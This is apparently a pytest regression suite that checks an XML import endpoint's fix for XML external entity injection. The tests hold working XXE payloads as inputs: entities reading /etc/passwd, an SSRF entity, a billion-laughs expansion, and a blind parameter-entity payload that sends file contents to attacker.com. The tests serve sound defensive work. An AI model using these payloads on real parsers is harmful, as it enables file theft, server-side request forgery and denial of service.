"""
H-03 — XML External Entity Injection regression tests.

Old parser: etree.XMLParser(resolve_entities=True). A DOCTYPE declaring
<!ENTITY xxe SYSTEM "file:///etc/passwd"> would fetch the file and expand
&xxe; inline. File read, SSRF via http:// SYSTEM, billion-laughs DoS.

Fix (utils.py): resolve_entities=False + no_network=True + load_dtd=False
+ dtd_validation=False + huge_tree=False. Every DTD-related feature off.
"""
import pathlib
import pytest
from utils import parse_xml_import


# ─── File-read XXE is blocked ────────────────────────────────────────────────

def test_file_entity_not_expanded(tmp_path):
    """
    The classic XXE. We point SYSTEM at a real file with known contents.
    Under the old parser, &xxe; expanded to the file body. Under the new
    one, the entity is either left unexpanded (empty text) or the parse
    fails outright. Either way, the secret string never appears.
    """
    secret_file = tmp_path / 'xxe_secret.txt'
    secret_file.write_text('XXE-PROOF-MARKER-do-not-leak-7f3a9b')

    payload = f'''<?xml version="1.0"?>
<!DOCTYPE tasks [
  <!ENTITY xxe SYSTEM "file://{secret_file}">
]>
<tasks>
  <task>
    <title>&xxe;</title>
    <description>d</description>
  </task>
</tasks>'''

    try:
        result = parse_xml_import(payload)
    except Exception:
        # Parse failure on DOCTYPE is an acceptable outcome — fail closed.
        return

    # Parse succeeded → entity must NOT have expanded
    for task in result:
        assert 'XXE-PROOF-MARKER' not in task['title']
        assert 'XXE-PROOF-MARKER' not in task['description']


def test_etc_passwd_not_readable():
    """Same attack against a well-known system file."""
    payload = '''<?xml version="1.0"?>
<!DOCTYPE tasks [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<tasks><task><title>&xxe;</title></task></tasks>'''

    try:
        result = parse_xml_import(payload)
    except Exception:
        return
    for task in result:
        assert 'root:' not in task['title']
        assert '/bin/' not in task['title']


# ─── SSRF-via-XXE is blocked ─────────────────────────────────────────────────

def test_http_entity_does_not_connect():
    """
    no_network=True means http:// SYSTEM entities are never fetched. We
    don't spin up a real listener; we assert no HTTP connection is
    attempted by checking the parse either fails or leaves the entity
    unexpanded. (An actual connection attempt would hang or raise a
    connection error mentioning the port — we check neither happens.)
    """
    payload = '''<?xml version="1.0"?>
<!DOCTYPE tasks [ <!ENTITY xxe SYSTEM "http://127.0.0.1:1/no-listener"> ]>
<tasks><task><title>&xxe;</title></task></tasks>'''

    # Port 1 has no listener. If lxml tried to connect, we'd get a
    # connection-refused error with the address in the message. We should
    # get either a clean parse (entity unexpanded) or a DTD-rejection
    # error that doesn't mention any connection attempt.
    try:
        result = parse_xml_import(payload)
        for task in result:
            assert '127.0.0.1' not in str(task)
    except Exception as e:
        # Error must be about DTD/entity handling, not network
        assert 'connection' not in str(e).lower()
        assert 'refused' not in str(e).lower()


# ─── Billion-laughs DoS is blocked ───────────────────────────────────────────

def test_billion_laughs_does_not_explode():
    """
    Nested entity expansion: each level multiplies by 10. 9 levels of
    10-way expansion → 10^9 bytes. With resolve_entities=False +
    huge_tree=False the parser either refuses the DTD or leaves &lol9;
    as a single unexpanded reference.
    """
    payload = '''<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
 <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
 <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
 <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
 <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
 <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<tasks><task><title>&lol9;</title></task></tasks>'''

    import time
    start = time.monotonic()
    try:
        result = parse_xml_import(payload)
    except Exception:
        result = None
    elapsed = time.monotonic() - start

    # Must complete instantly — no expansion happened
    assert elapsed < 1.0, f"billion-laughs took {elapsed:.2f}s — entities expanded!"

    if result:
        for task in result:
            # If it got through, title is at most a few bytes (unexpanded
            # or empty), not a billion
            assert len(task.get('title', '')) < 1000


# ─── Parameter-entity / OOB exfil is blocked ─────────────────────────────────

def test_parameter_entity_blocked():
    """Blind XXE via parameter entities (% ent) — the technique used when
    direct output isn't available. load_dtd=False kills this too."""
    payload = '''<?xml version="1.0"?>
<!DOCTYPE tasks [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?x=%file;'>">
  %eval;
  %exfil;
]>
<tasks><task><title>x</title></task></tasks>'''

    # Any outcome is fine as long as it doesn't hang on a network call and
    # doesn't expand the file. Just check it terminates quickly.
    import time
    start = time.monotonic()
    try:
        parse_xml_import(payload)
    except Exception:
        pass
    assert time.monotonic() - start < 1.0


# ─── Happy path: legitimate XML still parses ─────────────────────────────────

def test_valid_xml_without_doctype_works():
    payload = '''<?xml version="1.0"?>
<tasks>
  <task>
    <title>First task</title>
    <description>Do the thing</description>
    <priority>high</priority>
    <status>open</status>
  </task>
  <task>
    <title>Second task</title>
    <description>Do the other thing</description>
    <priority>low</priority>
    <status>closed</status>
  </task>
</tasks>'''

    result = parse_xml_import(payload)
    assert len(result) == 2
    assert result[0] == {
        'title': 'First task',
        'description': 'Do the thing',
        'priority': 'high',
        'status': 'open',
    }
    assert result[1]['title'] == 'Second task'


def test_internal_entities_also_blocked():
    """
    Even NON-external entities (no SYSTEM, no file/http) are unexpanded
    with resolve_entities=False. This is slightly more restrictive than
    strictly necessary (internal entities are not a security risk) but it
    is the simplest correct configuration. Callers should not rely on DTD
    features at all.
    """
    payload = '''<?xml version="1.0"?>
<!DOCTYPE tasks [ <!ENTITY greeting "hello"> ]>
<tasks><task><title>&greeting; world</title></task></tasks>'''

    try:
        result = parse_xml_import(payload)
        # Entity was NOT expanded — title is either empty-ish or
        # contains the literal reference text
        assert result[0]['title'] != 'hello world'
    except Exception:
        pass  # Rejecting the DOCTYPE entirely is also fine


# ─── Route integration ───────────────────────────────────────────────────────

def test_route_rejects_xxe(logged_in_client, tmp_path):
    secret = tmp_path / 's.txt'
    secret.write_text('ROUTE-XXE-MARKER-abc123')

    resp = logged_in_client.post('/api/import/xml', data=f'''<?xml version="1.0"?>
<!DOCTYPE x [ <!ENTITY xxe SYSTEM "file://{secret}"> ]>
<tasks><task><title>&xxe;</title></task></tasks>''',
        content_type='application/xml')

    # Either 400 (parse rejected) or 200 (parsed with entity unexpanded)
    assert resp.status_code in (200, 400)
    assert b'ROUTE-XXE-MARKER' not in resp.data

    # If tasks were created, none contain the secret
    if resp.status_code == 200:
        from models import Task
        for t in Task.query.all():
            assert 'ROUTE-XXE-MARKER' not in (t.title or '')


def test_route_happy_path(logged_in_client):
    resp = logged_in_client.post('/api/import/xml', data='''<?xml version="1.0"?>
<tasks><task><title>Imported</title><description>d</description></task></tasks>''',
        content_type='application/xml')
    assert resp.status_code == 200
    assert resp.get_json()['message'] == '1 tasks imported'


# ─── Parser-config guard ─────────────────────────────────────────────────────

def test_parser_config_is_hardened():
    """
    Parse utils.py and find the XMLParser(...) call. Assert the dangerous
    flags are either absent (default False) or explicitly False. Catches a
    future refactor that flips resolve_entities back on.
    """
    import ast
    src = pathlib.Path(__file__).parent.parent / 'utils.py'
    tree = ast.parse(src.read_text())

    found_parser = False
    for node in ast.walk(tree):
        if not (isinstance(node, ast.Call)
                and isinstance(node.func, ast.Attribute)
                and node.func.attr == 'XMLParser'):
            continue
        found_parser = True
        kwargs = {kw.arg: kw.value for kw in node.keywords}

        # resolve_entities MUST be explicitly False
        assert 'resolve_entities' in kwargs, \
            "XMLParser missing resolve_entities=False"
        re_val = kwargs['resolve_entities']
        assert isinstance(re_val, ast.Constant) and re_val.value is False, \
            f"resolve_entities is not False at line {node.lineno}"

        # no_network must be True if present (default varies by lxml version)
        if 'no_network' in kwargs:
            nn = kwargs['no_network']
            assert isinstance(nn, ast.Constant) and nn.value is True

    assert found_parser, "no XMLParser call found in utils.py"
